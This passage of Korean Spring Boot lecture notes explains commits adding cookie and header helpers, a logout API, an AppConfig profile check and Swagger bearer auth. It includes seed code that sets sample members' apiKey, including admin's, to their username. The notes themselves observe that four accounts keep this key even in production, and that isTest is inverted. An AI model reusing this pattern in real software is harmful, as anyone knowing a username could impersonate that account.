- **[33]** `getActor`의 쿠키 갈래가 한 줄이 됐습니다. "apiKey 쿠키 값, 없으면 빈 문자열"이라고 읽힙니다.
- **[46]** 쿠키 이름(`name`)과, 쿠키가 없을 때 돌려줄 값(`defaultValue`)을 받습니다. 지금은 `getActor`에서만 쓰므로 `private`입니다.
- **[47~52]** 047의 코드와 같고, 고정돼 있던 `"apiKey"`가 `name`으로, `""`가 `defaultValue`로 바뀌었을 뿐입니다. 덕분에 apiKey가 아닌 다른 쿠키도 같은 메서드로 꺼낼 수 있습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

### 커밋 049: 헤더 값 꺼내는 로직을 `Rq.getHeader`로 분리 (52강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `getHeader(name, defaultValue)` 메서드 추가, `getActor`의 `Authorization` 헤더 읽기와 null 검사를 이 메서드로 대체 |

048에서 쿠키 쪽을 정리한 것처럼 헤더 쪽도 정리합니다. 이제 `getActor`는 "헤더에서 꺼내기 / 쿠키에서 꺼내기 / 회원 찾기"만 남아 흐름이 한눈에 보입니다. 동작은 바뀌지 않습니다.

#### 코드 상세 설명

> 줄 번호는 049 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
22      public Member getActor() {
23          String apiKey;
24
25          String headerAuthorization = getHeader("Authorization", "");
26
27          if (!headerAuthorization.isBlank()) {
28              if (!headerAuthorization.startsWith("Bearer "))
29                  throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
30
31              apiKey = headerAuthorization.substring("Bearer ".length()).trim();
32          } else {
33              apiKey = getCookieValue("apiKey", "");
34          }
...
46      private String getHeader(String name, String defaultValue) {
47          return Optional
48                  .ofNullable(req.getHeader(name))
49                  .filter(headerValue -> !headerValue.isBlank())
50                  .orElse(defaultValue);
51      }
```

- **[25]** `req.getHeader("Authorization")`는 헤더가 없으면 `null`을 돌려줬습니다. `getHeader("Authorization", "")`는 없으면 `""`를 돌려주므로 결과가 **절대 `null`이 아닙니다.**
- **[27]** 그래서 조건이 `headerAuthorization != null && !headerAuthorization.isBlank()`에서 `!headerAuthorization.isBlank()`로 짧아졌습니다.
- **[46~51]** `getCookieValue`와 짝을 이루는 메서드입니다.
  - **[48]** 헤더 값을 `Optional`로 감쌉니다. 헤더가 없으면 빈 `Optional`이 됩니다.
  - **[49]** 헤더가 있더라도 공백뿐이면 없는 것으로 칩니다(`filter`를 통과하지 못하면 빈 `Optional`).
  - **[50]** 비어 있으면 `defaultValue`를 돌려줍니다. 즉 "없음"과 "공백만 있음"을 똑같이 기본값으로 처리하며, 이는 기존 `null`/`isBlank` 검사와 같은 결과입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

## 53강: 샘플 회원은 apiKey를 username과 같게

지금 회원의 apiKey는 `Member` 생성자에서 `UUID.randomUUID()`로 만든 무작위 문자열입니다. 보안에는 맞지만, 개발하면서 Postman이나 Swagger로 API를 호출해 볼 때는 불편합니다. 매번 로그인해서 길고 외우기 힘든 apiKey를 복사해 와야 하고, DB를 새로 만들 때마다 값이 바뀝니다.

그래서 초기 데이터로 만드는 **샘플 회원 5명(`system`, `admin`, `user1`~`user3`)만큼은 apiKey를 username과 똑같이** 바꿉니다. 그러면 `Authorization: Bearer user1`처럼 아이디만 적어도 그 회원으로 인증됩니다. 개발 편의를 위한 조치이고, 운영 환경에서는 이러면 안 되므로 바로 다음 54강에서 조건을 겁니다.

53강은 커밋 하나(050)입니다.

### 커밋 050: 샘플 회원 5명의 apiKey를 username과 같게 설정 (53강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/entity/Member.java` | apiKey를 바꾸는 `modifyApiKey` 메서드 추가 (`lombok.Setter` import도 추가됐지만 쓰이지 않음) |
| `src/main/java/com/back/global/initData/BaseInitData.java` | `work1`에서 샘플 회원을 만든 직후 `modifyApiKey(username)`으로 apiKey를 username으로 덮어씀 |

이 커밋 이후 새로 만들어진 DB에서는 `system`, `admin`, `user1`, `user2`, `user3`의 apiKey가 각자의 username과 같습니다. 회원가입으로 새로 만든 회원은 여전히 UUID apiKey를 받습니다.

#### 코드 상세 설명

> 줄 번호는 050 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Member.java`**

```java
 8  import lombok.Setter;
...
20      @Column(unique = true)
21      private String apiKey;
22
23      public Member(String username, String password, String nickname) {
...
27          this.apiKey = UUID.randomUUID().toString();
28      }
...
34      public void modifyApiKey(String apiKey) {
35          this.apiKey = apiKey;
36      }
```

- **[8]** `lombok.Setter` import가 추가됐지만 클래스에 `@Setter`는 붙지 않았습니다. 강의 원본 코드 그대로이며 동작과는 관계없습니다.
- **[27]** 회원을 만들 때 apiKey는 여전히 UUID로 정해집니다. 이 커밋은 그 값을 **나중에 바꾸는** 방법만 추가합니다.
- **[34~36]** `modifyApiKey`: apiKey를 새 값으로 바꾸는 메서드입니다. 모든 필드에 세터를 여는 `@Setter` 대신, "apiKey 변경"이라는 의도가 드러나는 이름의 메서드 하나만 엽니다.
- **[20]** apiKey 컬럼은 `unique`입니다. 샘플 회원의 username도 서로 다르므로(username 역시 `unique`) apiKey를 username으로 바꿔도 겹치지 않습니다.

**② `BaseInitData.java`**

```java
33      @Transactional
34      public void work1() {
35          if (memberService.count() > 0) return;
36
37          Member memberSystem = memberService.join("system", "1234", "시스템");
38          memberSystem.modifyApiKey(memberSystem.getUsername());
39
40          Member memberAdmin = memberService.join("admin", "1234", "관리자");
41          memberAdmin.modifyApiKey(memberAdmin.getUsername());
...
49          Member memberUser3 = memberService.join("user3", "1234", "유저3");
50          memberUser3.modifyApiKey(memberUser3.getUsername());
51      }
```

- **[37], [40], [49]** 전에는 `memberService.join(...)`의 반환값을 버렸는데, 이제 변수로 받습니다. `join`은 저장한 `Member`를 돌려줍니다.
- **[38], [41], [50]** 받은 회원의 apiKey를 자기 username으로 바꿉니다. `user1`, `user2`도 같은 모양입니다.
- **[33]** `work1`은 `@Transactional`이고 `self.work1()`로 프록시를 거쳐 호출됩니다. 그래서 저장된 엔티티의 필드를 바꾸기만 해도, 트랜잭션이 끝날 때 JPA가 변경을 감지해 UPDATE 쿼리로 DB에 반영합니다. 따로 `save`를 다시 부르지 않아도 되는 이유입니다.
- **[35]** 회원이 하나라도 있으면 바로 빠져나갑니다. 즉 이 변경은 **회원 테이블이 비어 있을 때 새로 만드는 샘플 회원에만** 적용됩니다. 이미 만들어진 개발용 DB 파일(`db_dev`)에는 예전 UUID apiKey가 남아 있으므로, 바뀐 값을 보려면 DB 파일을 지우고 다시 실행해야 합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

## 54강: apiKey = username은 운영 모드가 아닐 때만

53강의 "apiKey를 username과 같게"는 개발용 편의 기능입니다. 운영(prod) 서버에서 그대로 실행되면 큰 구멍이 됩니다. 인증은 `Rq.getActor`가 요청의 apiKey로 회원을 찾는 방식(`memberService.findByApiKey(apiKey)`)이므로, apiKey가 username과 같다면 **username만 아는 사람은 누구나 그 회원 행세를 할 수 있습니다.** 예를 들어 `Authorization: Bearer admin` 한 줄이면 관리자로 인증됩니다. username은 비밀번호와 달리 비밀로 다루는 값이 아니고, `admin` 같은 샘플 아이디는 누구나 짐작할 수 있습니다. 그래서 이 작업은 **운영 모드가 아닐 때만**(개발·테스트에서만) 하도록 조건을 겁니다.

"지금 어떤 모드(프로필)로 실행 중인가"는 스프링의 `Environment`에 물어보면 됩니다. 다만 쓰는 곳마다 `Environment`를 주입받고 `environment.matchesProfiles("dev")`라고 쓰는 것은 번거롭습니다. 그래서 `AppConfig` 클래스를 만들고 `AppConfig.isDev()`, `AppConfig.isNotProd()`처럼 **어디서든 바로 부를 수 있는 static 메서드**로 감쌉니다. 강의 노트가 드는 이유는 두 가지입니다.

- **편의성**: 다른 클래스에서 환경을 확인할 때 `Environment`를 주입받을 필요 없이 `AppConfig.isDev()`처럼 호출하면 됩니다.
- **가독성**: `if (AppConfig.isDev())`가 `if (environment.matchesProfiles("dev"))`보다 읽기 쉽습니다.

문제는 static 메서드가 쓰는 `environment`도 static 필드여야 한다는 점입니다. 스프링의 의존성 주입은 빈 **객체**에 값을 넣어 주는 것이라 static 필드에 바로 주입되지는 않습니다. 그래서 빈이 만들어질 때 호출되는 생성자나 세터 안에서 **static 필드에 직접 대입**하는 방법을 씁니다. 이때 롬복(`@RequiredArgsConstructor` 등)은 쓸 수 없고 직접 코드를 작성해야 합니다.

54강은 커밋 두 개입니다. 생성자 주입으로 static 필드를 채우는 `AppConfig`를 만들어 `BaseInitData`에 적용하고(051), 같은 일을 세터 주입으로 바꿉니다(052).

### 커밋 051: `AppConfig` 추가, 운영 모드가 아닐 때만 apiKey를 username으로 (54강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/app/AppConfig.java` | 새 파일. 생성자로 `Environment`를 받아 static 필드에 저장하고, `isDev`·`isTest`·`isProd`·`isNotProd` static 메서드 제공 |
| `src/main/java/com/back/global/initData/BaseInitData.java` | 샘플 회원 apiKey 변경에 `if (AppConfig.isNotProd())` 조건 추가 |

현재 프로필이 `prod`가 아닐 때만 샘플 회원의 apiKey를 username으로 바꾸도록 하는 커밋입니다. 지금 이 프로젝트의 프로필은 `dev`(기본, `application.yaml`의 `spring.profiles.active`)와 `test`(테스트의 `@ActiveProfiles("test")`)뿐이므로 실제 동작은 아직 달라지지 않습니다.

#### 코드 상세 설명

> 줄 번호는 051 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AppConfig.java`**

```java
 6  @Configuration
 7  public class AppConfig {
 8      private static Environment environment;
 9
10      public AppConfig(Environment environment) {
11          AppConfig.environment = environment;
12      }
13
14      public static boolean isDev() {
15          return environment.matchesProfiles("dev");
16      }
17
18      public static boolean isTest() {
19          return !environment.matchesProfiles("test");
20      }
21
22      public static boolean isProd() {
23          return environment.matchesProfiles("prod");
24      }
25
26      public static boolean isNotProd() {
27          return !isProd();
28      }
29  }
```

- **[6]** `@Configuration`: 이 클래스를 스프링 빈(설정 클래스)으로 등록합니다. 빈이므로 앱이 시작될 때 스프링이 객체를 하나 만들고, 그때 생성자가 호출됩니다.
- **[8]** `Environment`: 현재 활성 프로필, 설정값 등 실행 환경 정보를 가진 스프링 객체입니다. **`static`** 필드라서 객체가 아니라 클래스에 하나만 있고, static 메서드에서 쓸 수 있습니다.
- **[10~12]** 생성자 주입입니다. 스프링이 빈을 만들 때 생성자 파라미터로 `Environment`를 넘겨 주고, 생성자는 그 값을 static 필드에 대입합니다. `this.environment`가 아니라 **`AppConfig.environment`** 로 쓴 것은 static 필드라는 것을 드러내기 위해서입니다. 롬복 `@RequiredArgsConstructor`는 `final` 인스턴스 필드용 생성자를 만들 뿐이라 이런 대입을 해 주지 못하므로 직접 작성합니다.
- **[14~16]** `matchesProfiles("dev")`: 현재 활성 프로필에 `dev`가 포함되면 `true`입니다.
- **[18~20]** `isTest`는 앞에 `!`가 붙어 있어 **test 프로필이 아닐 때 `true`** 를 돌려줍니다. 이름과 반대로 동작하지만 강의 원본 코드 그대로이며, 지금은 이 메서드를 부르는 곳이 없습니다.
- **[22~28]** `isProd`는 `prod` 프로필일 때 `true`, `isNotProd`는 그 반대입니다. "운영이 아닐 때"라는 조건을 읽기 쉽게 쓰려고 따로 만듭니다.

**② `BaseInitData.java`**

```java
 7  import com.back.global.app.AppConfig;
...
38          Member memberSystem = memberService.join("system", "1234", "시스템");
39          if (AppConfig.isNotProd()) memberSystem.modifyApiKey(memberSystem.getUsername());
40
41          Member memberAdmin = memberService.join("admin", "1234", "관리자");
42          memberAdmin.modifyApiKey(memberAdmin.getUsername());
43          if (AppConfig.isNotProd()) memberAdmin.modifyApiKey(memberAdmin.getUsername());
...
53          Member memberUser3 = memberService.join("user3", "1234", "유저3");
54          memberUser3.modifyApiKey(memberUser3.getUsername());
55          if (AppConfig.isNotProd()) memberUser3.modifyApiKey(memberUser3.getUsername());
```

- **[39]** `AppConfig.isNotProd()`: `Environment`를 주입받지 않고도 클래스 이름으로 바로 프로필을 확인합니다. 운영이 아닐 때만 apiKey를 username으로 바꿉니다.
- **[42~43], [54~55]** `admin`, `user1`~`user3`은 조건 붙은 줄이 **추가만 되고 기존 줄(조건 없는 `modifyApiKey`)이 남아 있습니다.** 강의 원본 코드 그대로입니다. 그래서 엄밀히는 `system`만 운영 모드에서 apiKey 변경을 건너뛰고, 나머지 넷은 운영 모드에서도 바뀝니다. 개발·테스트 모드에서는 같은 값을 두 번 넣을 뿐이라 결과가 같습니다.
- `BaseInitData`의 `work1`은 앱이 다 뜬 뒤 실행되는 `ApplicationRunner`에서 호출되므로, 그 시점에는 `AppConfig` 빈이 이미 만들어져 static 필드가 채워져 있습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

### 커밋 052: `AppConfig`의 static 필드를 세터 주입으로 채우기 (54강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/app/AppConfig.java` | 생성자 대신 `@Autowired`가 붙은 `setEnvironment` 세터에서 static 필드에 대입 |

static 필드에 값을 넣는 또 다른 방법인 **세터 주입**으로 바꿉니다. 동작은 051과 같습니다. 강의 노트는 두 방법을 모두 소개하며, 어느 쪽이든 롬복으로는 만들 수 없어 직접 작성해야 한다고 정리합니다.

#### 코드 상세 설명

> 줄 번호는 052 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AppConfig.java`**

```java
 3  import org.springframework.beans.factory.annotation.Autowired;
...
 7  @Configuration
 8  public class AppConfig {
 9      private static Environment environment;
10
11      @Autowired
12      public void setEnvironment(Environment environment) {
13          AppConfig.environment = environment;
14      }
```

- **[11]** `@Autowired`를 메서드에 붙이면, 스프링이 빈을 만든 뒤 이 메서드를 호출하면서 파라미터에 맞는 빈(`Environment`)을 넣어 줍니다. 이것이 세터 주입입니다.
- **[12]** 세터 자체에는 **`static`을 붙이지 않습니다.** 강의 노트의 순서 그대로, ① static 필드를 선언하고 ② static이 아닌 세터를 만들고 ③ 세터에 `@Autowired`를 붙이면 ④ 스프링이 빈을 만들 때 세터를 호출해 static 필드가 채워집니다. 스프링의 주입은 빈 객체를 대상으로 하므로 static 메서드에는 주입이 일어나지 않습니다.
- **[13]** 하는 일은 051의 생성자와 같습니다. 받은 `Environment`를 static 필드에 대입합니다.
- 생성자가 사라졌으므로 이제 `AppConfig`는 기본 생성자로 만들어집니다. `isDev()`, `isNotProd()` 등 나머지 메서드는 그대로입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (24개)

## 55강: HttpOnly 쿠키는 백엔드만 지울 수 있다, 로그아웃 API

48~49강에서 로그인하면 apiKey를 **HttpOnly 쿠키**로 내려 주게 했습니다. 46강에서 본 것처럼 HttpOnly 쿠키는 자바스크립트로 접근할 수 없습니다. 이것은 XSS로부터 apiKey를 지켜 주는 장점이지만, 동시에 **프론트엔드가 이 쿠키를 지울 수도 없다**는 뜻입니다. 쿠키를 지워야 로그아웃이 되는데 프론트엔드 코드로는 손댈 수 없으니, **HttpOnly 쿠키는 오직 백엔드만 삭제할 수 있습니다.** 그래서 "쿠키를 지워 달라"고 서버에 부탁하는 **로그아웃 API**가 필요합니다.

백엔드가 쿠키를 지우는 방법도 `Set-Cookie` 응답 헤더입니다. 같은 이름의 쿠키를 **`Max-Age=0`** 으로 다시 보내면, 브라우저는 "유효 시간이 0초 남은 쿠키"로 보고 그 쿠키를 바로 삭제합니다. 로그아웃 요청의 응답 헤더를 보면 `Set-Cookie: apiKey=; Max-Age=0; ...` 형태의 헤더가 추가된 것을 확인할 수 있습니다. Postman에서는 요청 화면의 `Cookies` 버튼으로 현재 저장된 쿠키를 보며 로그인 후 생기고 로그아웃 후 사라지는 것을 확인합니다.

Postman의 `로그아웃` 요청에는 응답 후 스크립트(22강의 Post-response)를 달아, 콜렉션 변수 `apiKey`도 함께 비웁니다.

```js
pm.collectionVariables.set("apiKey", "");
```

55강은 커밋 두 개입니다. 로그아웃 테스트를 먼저 추가하고(053), 로그아웃 API와 `Rq.deleteCookie`를 구현해 통과시킵니다(054).

### 커밋 053: 로그아웃 API 테스트 추가 (55강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | 로그아웃 테스트 `t6` 추가, `MockMvcRequestBuilders`의 static import를 `*`로 바꿔 `delete`도 쓸 수 있게 함 |

로그아웃 API의 기대 동작을 먼저 테스트로 적습니다. `DELETE /api/v1/members/logout`은 아직 없으므로 이 시점에는 로그아웃 테스트가 실패합니다(다음 커밋 054에서 통과시킵니다).

| 경우 | 요청 | 응답 |
|---|---|---|
| 로그아웃 | `DELETE /api/v1/members/logout` | `200`, `resultCode: "200-1"`, `msg: "로그아웃 되었습니다."`, `Set-Cookie: apiKey=` (`Max-Age=0`, `Path=/`, `HttpOnly`) |

#### 코드 상세 설명

> 줄 번호는 053 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
19  import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.*;
...
162     @Test
163     @DisplayName("로그아웃")
164     void t6() throws Exception {
165         ResultActions resultActions = mvc
166                 .perform(
167                         delete("/api/v1/members/logout")
168                 )
169                 .andDo(print());
170
171         resultActions
172                 .andExpect(handler().handlerType(ApiV1MemberController.class))
173                 .andExpect(handler().methodName("logout"))
174                 .andExpect(status().isOk())
175                 .andExpect(jsonPath("$.resultCode").value("200-1"))
176                 .andExpect(jsonPath("$.msg").value("로그아웃 되었습니다."))
177                 .andExpect(result -> {
178                     Cookie apiKeyCookie = result.getResponse().getCookie("apiKey");
179                     assertThat(apiKeyCookie.getValue()).isEmpty();
180                     assertThat(apiKeyCookie.getMaxAge()).isEqualTo(0);
181                     assertThat(apiKeyCookie.getPath()).isEqualTo("/");
182                     assertThat(apiKeyCookie.isHttpOnly()).isTrue();
183                 });
184     }
```

- **[19]** 전에는 `get`, `post`를 하나씩 import했는데, `delete`까지 필요해지자 `MockMvcRequestBuilders.*`로 한꺼번에 가져옵니다.
- **[167]** `delete(...)`: HTTP **DELETE** 메서드로 요청합니다. 로그아웃은 로그인 상태(쿠키)를 없애는 요청이라 DELETE를 씁니다. 로그인하지 않은 상태로 요청하는데, 로그아웃은 "쿠키를 지우라는 응답"만 주면 되므로 누가 요청했는지 확인하지 않습니다.
- **[172~173]** `ApiV1MemberController`의 `logout` 메서드가 요청을 처리해야 합니다.
- **[177~183]** 48강 로그인 테스트처럼 람다로 응답의 `apiKey` 쿠키를 직접 꺼내 검사합니다. 이번에는 "쿠키가 지워지라는 응답"인지 확인합니다.
  - **[179]** 값은 빈 문자열입니다.
  - **[180]** `getMaxAge()`가 `0`이어야 합니다. 브라우저는 `Max-Age=0`인 쿠키를 받으면 그 쿠키를 삭제합니다.
  - **[181~182]** `path`는 `/`, `HttpOnly`도 켜져 있어야 합니다. 로그인 때 만든 쿠키(49강)와 같은 속성으로 보내야 그 쿠키를 가리키게 됩니다.

**테스트 결과**: `./gradlew test` 25개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 로그아웃`

### 커밋 054: 로그아웃 API와 `Rq.deleteCookie` 구현 (55강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `DELETE /api/v1/members/logout` 추가. 쓰지 않게 된 `Cookie`, `HttpServletResponse` import 제거 |
| `src/main/java/com/back/global/rq/Rq.java` | 값이 빈 문자열이고 `Max-Age=0`인 쿠키를 응답에 추가하는 `deleteCookie(name)` 추가 |

로그아웃 요청을 받으면 apiKey 쿠키를 지우라는 `Set-Cookie` 헤더를 응답합니다. 053의 로그아웃 테스트를 통과시키는 커밋입니다. 서버 DB의 apiKey는 그대로이고, 브라우저에 저장된 쿠키만 없어집니다.

#### 코드 상세 설명

> 줄 번호는 054 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
10  import io.swagger.v3.oas.annotations.tags.Tag;
11  import jakarta.validation.Valid;
...
86          rq.setCookie("apiKey", member.getApiKey());
...
99      @DeleteMapping("/logout")
100     public RsData<Void> logout() {
101         rq.deleteCookie("apiKey");
102
103         return new RsData<>(
104                 "200-1",
105                 "로그아웃 되었습니다."
106         );
107     }
```

- **[10~11]** `jakarta.servlet.http.Cookie`, `HttpServletResponse` import가 빠졌습니다. 48강(042)에서 쿠키 만드는 코드를 `Rq.setCookie`로 옮긴 뒤 남아 있던, 쓰이지 않는 import를 정리한 것입니다.
- **[86]** 로그인은 그대로 `rq.setCookie`로 쿠키를 만듭니다. 로그아웃은 그 짝인 `rq.deleteCookie`를 씁니다.
- **[99]** `@DeleteMapping("/logout")`: 클래스의 `@RequestMapping("/api/v1/members")`와 합쳐져 `DELETE /api/v1/members/logout`을 처리합니다.
- **[100]** 돌려줄 데이터가 없으므로 `RsData<Void>`이고, [103~106]처럼 결과 코드와 메시지만 담는 생성자를 씁니다.
- **[101]** 쿠키 삭제는 `Rq`에 맡깁니다. HttpOnly 쿠키는 프론트엔드가 지울 수 없으므로, 이 한 줄이 로그아웃의 핵심입니다.

**② `Rq.java`**

```java
62      public void setCookie(String name, String value) {
63          Cookie cookie = new Cookie(name, value);
64          cookie.setPath("/");
65          cookie.setHttpOnly(true);
66
67          resp.addCookie(cookie);
68      }
69
70      public void deleteCookie(String name) {
71          Cookie cookie = new Cookie(name, "");
72          cookie.setPath("/");
73          cookie.setHttpOnly(true);
74          cookie.setMaxAge(0);
75
76          resp.addCookie(cookie);
77      }
```

- **[71]** 같은 이름으로 값이 빈 쿠키를 만듭니다.
- **[72~73]** `setCookie`([64~65])와 같은 `path`, `HttpOnly`를 줍니다. 로그인 때 만든 쿠키와 같은 쿠키를 가리키도록 속성을 맞추는 것입니다.
- **[74]** `setMaxAge(0)`: 응답 헤더에 `Max-Age=0`이 붙습니다. 쿠키의 남은 수명이 0초라는 뜻이라 브라우저가 이 쿠키를 즉시 삭제합니다. (`setMaxAge`를 부르지 않은 `setCookie`의 쿠키에는 `Max-Age`가 없습니다.)
- **[76]** 만든 쿠키를 응답에 추가하면 `Set-Cookie` 헤더로 나갑니다. 쿠키를 만들 때와 지울 때 모두 같은 통로(`Set-Cookie`)를 쓴다는 점이 44강 표의 "백엔드에서 조작 가능"입니다.
- `setCookie`와 `deleteCookie`가 거의 같은 코드라는 점은 59강에서 정리합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (25개)

## 56강: 쿠키 덕분에 OpenAPI 문서에서도 로그인·로그아웃 (커밋 없음)

코드는 바꾸지 않고, 55강까지 만든 쿠키 로그인/로그아웃이 **OpenAPI 문서(Swagger UI, http://localhost:8080/swagger-ui/index.html)** 에서도 그대로 동작하는 것을 확인합니다. Swagger UI는 브라우저에서 돌아가는 페이지이고, 거기서 누르는 "Try it out → Execute"도 브라우저가 보내는 요청입니다. 그래서 44~45강에서 본 것처럼 쿠키가 자동으로 저장되고 자동으로 전송됩니다.

크롬 개발자 도구의 Application 탭 → Cookies에서 다음 순서로 확인합니다.

1. 처음에는 `apiKey` 쿠키가 당연히 없습니다.
2. Swagger UI에서 로그인 API(`POST /api/v1/members/login`)를 실행하면 응답의 `Set-Cookie`로 **`apiKey` 쿠키가 생깁니다.**
3. 그 상태에서 글 작성 API(`POST /api/v1/posts`)를 실행하면, 따로 apiKey를 입력하지 않았는데도 **글이 작성됩니다.** 브라우저가 `apiKey` 쿠키를 `Cookie` 헤더에 넣어 보냈고, 51강의 `getActor`가 `Authorization` 헤더가 없으니 쿠키에서 apiKey를 찾았기 때문입니다.
4. 로그아웃 API(`DELETE /api/v1/members/logout`)를 실행하면 `Max-Age=0` 쿠키가 내려와 **`apiKey` 쿠키가 삭제됩니다.**

쿠키 방식 덕분에 API 문서 페이지가 그대로 "로그인되는 테스트 도구"가 된 셈입니다.

## 57강: `@SecurityScheme`으로 OpenAPI 문서에 로그인 기능 넣기

56강에서는 로그인 API를 실행해 쿠키를 받는 방법으로 Swagger UI에서 인증했습니다. 하지만 이 서버는 47강에서 정한 대로 **`Authorization` 헤더**로도 인증을 받습니다. 앱 같은 클라이언트가 쓰는 이 경로는 쿠키가 아니라 요청마다 `Authorization: Bearer <apiKey>` 헤더를 붙여야 하는데, Swagger UI의 각 API 화면에는 이 헤더를 넣을 칸이 없습니다.

**`@SecurityScheme`** 은 이 문제를 풀어 주는 어노테이션입니다. 강의 노트의 정의대로, OpenAPI 문서에서 실제 요청을 테스트할 때 **HTTP 요청의 `Authorization` 헤더에 들어갈 값을 문서 화면에서 직접 설정할 수 있게** 해 줍니다. 이 어노테이션으로 인증 방식을 선언하면 Swagger UI 오른쪽 위에 **`Authorize` 버튼(로그인 버튼)** 이 생기고, 거기에 apiKey를 한 번 입력해 두면 요청마다 `Authorization` 헤더가 붙습니다. 53강에서 샘플 회원의 apiKey를 username과 같게 해 두었으므로 `user1`처럼 아이디만 입력해도 됩니다.

다만 인증 방식을 선언한 것만으로는 부족하고, **어느 API가 그 인증 정보를 쓸지**도 표시해야 합니다. 그것이 `@SecurityRequirement`입니다.

57강은 커밋 두 개입니다. `SpringDocConfig`에 `@SecurityScheme`을 추가해 Authorize 버튼을 만들고(055), 각 API 컨트롤러에 `@SecurityRequirement(name = "bearerAuth")`를 붙여 입력한 값이 실제 요청에 쓰이게 합니다(056).

### 커밋 055: `SpringDocConfig`에 `@SecurityScheme` 추가 (57강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/springDoc/SpringDocConfig.java` | 이름이 `bearerAuth`인 HTTP Bearer 인증 방식을 `@SecurityScheme`으로 선언 |

OpenAPI 문서에 "이 API 서버는 `Authorization: Bearer ...` 방식으로 인증한다"는 정보를 추가합니다. 그 결과 Swagger UI에 **Authorize 버튼**이 생깁니다. 아직 어느 API에도 이 인증을 쓰라고 지정하지 않았으므로, 입력한 값이 요청에 실리게 되는 것은 다음 커밋(056)부터입니다.

#### 코드 상세 설명

> 줄 번호는 055 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SpringDocConfig.java`**

```java
 4  import io.swagger.v3.oas.annotations.enums.SecuritySchemeType;
...
 6  import io.swagger.v3.oas.annotations.security.SecurityScheme;
...
11  @Configuration
12  @OpenAPIDefinition(
13          info = @Info(
...
18  )
19  @SecurityScheme(
20          name = "bearerAuth",
21          type = SecuritySchemeType.HTTP,
22          bearerFormat = "JWT",
23          scheme = "bearer"
24  )
25  public class SpringDocConfig {
```

- **[12~18]** 기존 `@OpenAPIDefinition`(문서 제목·버전·설명)은 그대로입니다. `@SecurityScheme`도 같은 설정 클래스에 붙여 문서 전체에 대한 정보로 등록합니다.
- **[19]** `@SecurityScheme`: OpenAPI 문서에 인증 방식 하나를 선언합니다. 이 선언이 있으면 Swagger UI가 Authorize 버튼과 입력 창을 만들어 줍니다.
- **[20]** `name = "bearerAuth"`: 이 인증 방식의 이름입니다. 다음 커밋에서 컨트롤러가 `@SecurityRequirement(name = "bearerAuth")`로 이 이름을 가리킵니다. 두 곳의 이름이 같아야 연결됩니다.
- **[21]** `type = SecuritySchemeType.HTTP`: HTTP 표준 `Authorization` 헤더를 쓰는 인증이라는 뜻입니다.
- **[23]** `scheme = "bearer"`: `Authorization` 헤더 값을 `Bearer <값>` 형식으로 보낸다는 뜻입니다. Swagger UI의 입력 창에는 apiKey만 넣으면 되고 `Bearer ` 접두사는 붙여서 보내 줍니다. 서버 쪽 `Rq.getActor`도 `Bearer `로 시작하는 헤더를 기대하므로(51~52강) 형식이 맞습니다.
- **[22]** `bearerFormat = "JWT"`: 토큰이 어떤 형식인지 알려 주는 설명용 값입니다. 지금 우리 apiKey는 JWT가 아니지만, 60강부터 JWT 엑세스 토큰을 도입할 예정이라 강의 원본도 이렇게 적어 둡니다. 요청 동작에는 영향을 주지 않습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (25개)

### 커밋 056: 각 API 컨트롤러에 `@SecurityRequirement` 추가 (57강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | 클래스에 `@SecurityRequirement(name = "bearerAuth")` 추가 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | 클래스에 `@SecurityRequirement(name = "bearerAuth")` 추가 |
| `src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java` | 클래스에 `@SecurityRequirement(name = "bearerAuth")` 추가 |

055에서 만든 Authorize 버튼에 입력한 값을 **각 API 요청에서 실제로 사용**하도록 연결합니다. 이제 Swagger UI에서 Authorize에 apiKey(예: `user1`)를 넣어 두면, 회원·글·댓글 API를 실행할 때마다 `Authorization: Bearer user1` 헤더가 함께 전송됩니다.

| 경우 | 요청 | 결과 |
|---|---|---|
| Authorize에 `user1` 입력 후 글 작성 | `POST /api/v1/posts` + `Authorization: Bearer user1` | `user1` 명의로 글 작성 |
| Authorize 없이, 로그인 쿠키만 있을 때 | `POST /api/v1/posts` + `Cookie: apiKey=...` | 56강처럼 쿠키로 인증 |

